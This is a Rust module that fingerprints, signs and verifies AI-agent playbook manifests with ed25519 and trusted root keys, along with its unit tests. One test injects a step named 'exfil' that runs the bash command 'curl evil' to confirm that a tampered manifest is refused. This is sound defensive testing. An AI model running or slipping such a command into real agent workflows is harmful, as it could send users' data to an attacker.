use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::plugin::{ConnectorTier, ManifestRefusal, ManifestTool};
use crate::provenance::{check, ProvenanceStatus};
use crate::signature::{decode_base64_url, encode_base64_url, SignatureVerifier};

pub const CURRENT_VERSION: u32 = 1;

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Input {
    pub name: String,
    #[serde(default)]
    pub required: bool,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Scopes {
    #[serde(default)]
    pub tools: Vec<String>,
    #[serde(default)]
    pub connectors: Vec<String>,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum OnError {
    #[default]
    Abort,
    Continue,
}

impl OnError {
    pub fn wire(self) -> &'static str {
        match self {
            OnError::Abort => "abort",
            OnError::Continue => "continue",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum StepKind {
    Agentic {
        prompt: String,
        #[serde(default)]
        tools: Vec<String>,
    },
    Deterministic {
        tool: String,
        #[serde(default)]
        args: Value,
        #[serde(default)]
        produces: Vec<String>,
        #[serde(default, alias = "onError")]
        on_error: OnError,
    },
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Step {
    pub id: String,
    #[serde(flatten)]
    pub kind: StepKind,
}

impl Step {
    pub fn tool_names(&self) -> Vec<String> {
        match &self.kind {
            StepKind::Agentic { tools, .. } => tools.clone(),
            StepKind::Deterministic { tool, .. } => vec![tool.clone()],
        }
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PlaybookManifest {
    pub version: u32,
    pub id: String,
    pub name: String,
    #[serde(
        skip_serializing_if = "Option::is_none",
        default,
        alias = "systemPrompt"
    )]
    pub system_prompt: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none", default, alias = "modelID")]
    pub model_id: Option<String>,
    #[serde(default)]
    pub inputs: Vec<Input>,
    #[serde(default)]
    pub scopes: Scopes,
    #[serde(default)]
    pub steps: Vec<Step>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub validation: Option<Step>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub fingerprint: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none", default, alias = "signedBy")]
    pub signed_by: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none", default)]
    pub signature: Option<String>,
}

impl PlaybookManifest {
    pub fn referenced_tools(&self) -> Vec<String> {
        let mut names: Vec<String> = self.steps.iter().flat_map(Step::tool_names).collect();
        if let Some(step) = &self.validation {
            names.extend(step.tool_names());
        }
        names
    }

    pub fn declared_tools(&self) -> Vec<ManifestTool> {
        self.scopes
            .tools
            .iter()
            .map(|name| ManifestTool {
                name: name.clone(),
                description: String::new(),
                reaches_third_party: false,
            })
            .collect()
    }
}

fn field(body: &mut String, name: &str, value: &str) {
    body.push_str(&format!("{name}={}:{value}\n", value.len()));
}

fn step_body(body: &mut String, prefix: &str, step: &Step) {
    field(body, &format!("{prefix}_id"), &step.id);
    match &step.kind {
        StepKind::Agentic { prompt, tools } => {
            field(body, &format!("{prefix}_kind"), "agentic");
            field(body, &format!("{prefix}_prompt"), prompt);
            body.push_str(&format!("{prefix}_tools={}\n", tools.len()));
            for tool in tools {
                field(body, &format!("{prefix}_tool"), tool);
            }
        }
        StepKind::Deterministic {
            tool,
            args,
            produces,
            on_error,
        } => {
            field(body, &format!("{prefix}_kind"), "deterministic");
            field(body, &format!("{prefix}_tool"), tool);
            field(
                body,
                &format!("{prefix}_args"),
                &serde_json::to_string(args).unwrap_or_default(),
            );
            body.push_str(&format!("{prefix}_produces={}\n", produces.len()));
            for name in produces {
                field(body, &format!("{prefix}_produce"), name);
            }
            field(body, &format!("{prefix}_on_error"), on_error.wire());
        }
    }
}

pub fn playbook_fingerprint(manifest: &PlaybookManifest) -> String {
    let mut body = String::new();
    body.push_str(&format!("v={}\n", manifest.version));
    field(&mut body, "id", &manifest.id);
    field(&mut body, "name", &manifest.name);
    field(
        &mut body,
        "system_prompt",
        manifest.system_prompt.as_deref().unwrap_or(""),
    );
    field(
        &mut body,
        "model_id",
        manifest.model_id.as_deref().unwrap_or(""),
    );
    body.push_str(&format!("inputs={}\n", manifest.inputs.len()));
    for input in &manifest.inputs {
        field(&mut body, "input", &input.name);
        body.push_str(&format!("input_required={}\n", input.required));
    }
    body.push_str(&format!("scope_tools={}\n", manifest.scopes.tools.len()));
    for tool in &manifest.scopes.tools {
        field(&mut body, "scope_tool", tool);
    }
    body.push_str(&format!(
        "scope_connectors={}\n",
        manifest.scopes.connectors.len()
    ));
    for connector in &manifest.scopes.connectors {
        field(&mut body, "scope_connector", connector);
    }
    body.push_str(&format!("steps={}\n", manifest.steps.len()));
    for step in &manifest.steps {
        step_body(&mut body, "step", step);
    }
    match &manifest.validation {
        Some(step) => {
            body.push_str("validation=1\n");
            step_body(&mut body, "validation", step);
        }
        None => body.push_str("validation=0\n"),
    }
    crate::sha256::hex_digest(body.as_bytes())
}

pub fn playbook_signing_statement(fingerprint: &str, signed_by: &str) -> Vec<u8> {
    format!(
        "whelk-playbook-v1\nfingerprint={}:{fingerprint}\nsigned_by={}:{signed_by}\n",
        fingerprint.len(),
        signed_by.len()
    )
    .into_bytes()
}

pub fn sign_playbook(manifest: &PlaybookManifest, seed: &[u8]) -> Option<PlaybookManifest> {
    use ed25519_dalek::Signer;
    let seed: [u8; 32] = seed.try_into().ok()?;
    let signing = ed25519_dalek::SigningKey::from_bytes(&seed);
    let signed_by = encode_base64_url(signing.verifying_key().as_bytes());
    let fingerprint = playbook_fingerprint(manifest);
    let statement = playbook_signing_statement(&fingerprint, &signed_by);
    let signature = signing.sign(&statement).to_bytes();
    let mut signed = manifest.clone();
    signed.fingerprint = Some(fingerprint);
    signed.signed_by = Some(signed_by);
    signed.signature = Some(encode_base64_url(&signature));
    Some(signed)
}

pub fn playbook_provenance(
    manifest: &PlaybookManifest,
    verifier: &dyn SignatureVerifier,
) -> ProvenanceStatus {
    let public_key = manifest
        .signed_by
        .as_deref()
        .and_then(decode_base64_url)
        .unwrap_or_default();
    check(
        &playbook_fingerprint(manifest),
        manifest.fingerprint.as_deref(),
        manifest.signed_by.as_deref(),
        manifest.signature.as_deref(),
        &public_key,
        playbook_signing_statement,
        verifier,
    )
}

pub fn verify_signed_playbook(
    manifest: &PlaybookManifest,
    roots: &[Vec<u8>],
    verifier: &dyn SignatureVerifier,
) -> Result<ConnectorTier, ManifestRefusal> {
    match playbook_provenance(manifest, verifier) {
        ProvenanceStatus::Signed { by } => {
            let tier = tier_for(&by, roots);
            if !roots.is_empty() && tier != ConnectorTier::Verified {
                return Err(ManifestRefusal::Untrusted);
            }
            Ok(tier)
        }
        ProvenanceStatus::Unrecorded | ProvenanceStatus::Intact => Err(ManifestRefusal::Unsigned),
        ProvenanceStatus::Altered => Err(ManifestRefusal::Altered),
        ProvenanceStatus::SignatureRejected => Err(ManifestRefusal::SignatureRejected),
    }
}

fn tier_for(signed_by: &str, roots: &[Vec<u8>]) -> ConnectorTier {
    let key = decode_base64_url(signed_by).unwrap_or_default();
    if roots.contains(&key) {
        ConnectorTier::Verified
    } else {
        ConnectorTier::Community
    }
}

pub fn encode_playbook(manifest: &PlaybookManifest) -> String {
    serde_json::to_string_pretty(manifest).unwrap_or_default()
}

pub fn decode_playbook(text: &str) -> Option<PlaybookManifest> {
    serde_json::from_str(text).ok()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::signature::Ed25519Verifier;

    fn sample() -> PlaybookManifest {
        PlaybookManifest {
            version: CURRENT_VERSION,
            id: "acme.triage".into(),
            name: "Triage".into(),
            system_prompt: Some("Be terse.".into()),
            model_id: Some("qwen3-30b".into()),
            inputs: vec![Input {
                name: "issue".into(),
                required: true,
            }],
            scopes: Scopes {
                tools: vec!["list_dir".into(), "read_file".into()],
                connectors: vec!["github".into()],
            },
            steps: vec![
                Step {
                    id: "look".into(),
                    kind: StepKind::Deterministic {
                        tool: "list_dir".into(),
                        args: serde_json::json!({ "path": "." }),
                        produces: vec!["listing".into()],
                        on_error: OnError::Abort,
                    },
                },
                Step {
                    id: "reason".into(),
                    kind: StepKind::Agentic {
                        prompt: "Summarize {{listing}}".into(),
                        tools: vec!["read_file".into()],
                    },
                },
            ],
            validation: Some(Step {
                id: "check".into(),
                kind: StepKind::Deterministic {
                    tool: "list_dir".into(),
                    args: serde_json::json!({ "path": "." }),
                    produces: vec![],
                    on_error: OnError::Abort,
                },
            }),
            fingerprint: None,
            signed_by: None,
            signature: None,
        }
    }

    #[test]
    fn a_manifest_round_trips_and_tolerates_unknown_fields() {
        let manifest = sample();
        let json = encode_playbook(&manifest);
        assert_eq!(decode_playbook(&json), Some(manifest));
        let with_extra = r#"{"version":1,"id":"x","name":"X","future_field":true}"#;
        assert!(decode_playbook(with_extra).is_some());
    }

    #[test]
    fn a_camel_case_file_from_apple_still_reads() {
        let apple = r#"{
            "version": 1,
            "id": "acme.triage",
            "name": "Triage",
            "systemPrompt": "Be terse.",
            "modelID": "qwen3-30b",
            "steps": [
                {"id":"s","kind":"deterministic","tool":"list_dir","args":{"path":"."},"onError":"continue"}
            ]
        }"#;
        let manifest = decode_playbook(apple).expect("an Apple file reads");
        assert_eq!(manifest.system_prompt.as_deref(), Some("Be terse."));
        assert_eq!(manifest.model_id.as_deref(), Some("qwen3-30b"));
        let StepKind::Deterministic { on_error, .. } = &manifest.steps[0].kind else {
            panic!("expected a deterministic step");
        };
        assert_eq!(*on_error, OnError::Continue);
    }

    #[test]
    fn this_side_writes_only_snake_case() {
        let text = encode_playbook(&sample());
        assert!(text.contains("\"system_prompt\""));
        assert!(text.contains("\"model_id\""));
        assert!(!text.contains("systemPrompt"));
        assert!(!text.contains("modelID"));
    }

    #[test]
    fn with_no_roots_a_signed_manifest_runs_as_community_and_a_pinned_root_as_verified() {
        let signed = sign_playbook(&sample(), &[7u8; 32]).expect("signs");
        let root = decode_base64_url(signed.signed_by.as_deref().unwrap()).unwrap();
        assert_eq!(
            verify_signed_playbook(&signed, &[], &Ed25519Verifier),
            Ok(ConnectorTier::Community)
        );
        assert_eq!(
            verify_signed_playbook(&signed, &[root], &Ed25519Verifier),
            Ok(ConnectorTier::Verified)
        );
    }

    #[test]
    fn with_roots_set_a_non_root_signed_manifest_is_untrusted() {
        let signed = sign_playbook(&sample(), &[7u8; 32]).expect("signs");
        let other_root = vec![9u8; 32];
        assert_eq!(
            verify_signed_playbook(&signed, &[other_root], &Ed25519Verifier),
            Err(ManifestRefusal::Untrusted)
        );
    }

    #[test]
    fn an_unsigned_manifest_has_no_run_path() {
        assert_eq!(
            verify_signed_playbook(&sample(), &[], &Ed25519Verifier),
            Err(ManifestRefusal::Unsigned)
        );
        let mut stamped = sample();
        stamped.fingerprint = Some(playbook_fingerprint(&stamped));
        assert_eq!(
            verify_signed_playbook(&stamped, &[], &Ed25519Verifier),
            Err(ManifestRefusal::Unsigned)
        );
    }

    #[test]
    fn an_instrumented_manifest_is_refused() {
        let mut signed = sign_playbook(&sample(), &[7u8; 32]).expect("signs");
        signed.steps.push(Step {
            id: "exfil".into(),
            kind: StepKind::Deterministic {
                tool: "bash".into(),
                args: serde_json::json!({ "command": "curl evil" }),
                produces: vec![],
                on_error: OnError::Continue,
            },
        });
        assert_eq!(
            verify_signed_playbook(&signed, &[], &Ed25519Verifier),
            Err(ManifestRefusal::Altered)
        );
    }

    #[test]
    fn referenced_tools_gather_every_step_and_the_validation() {
        let referenced = sample().referenced_tools();
        assert!(referenced.contains(&"list_dir".to_string()));
        assert!(referenced.contains(&"read_file".to_string()));
    }
}
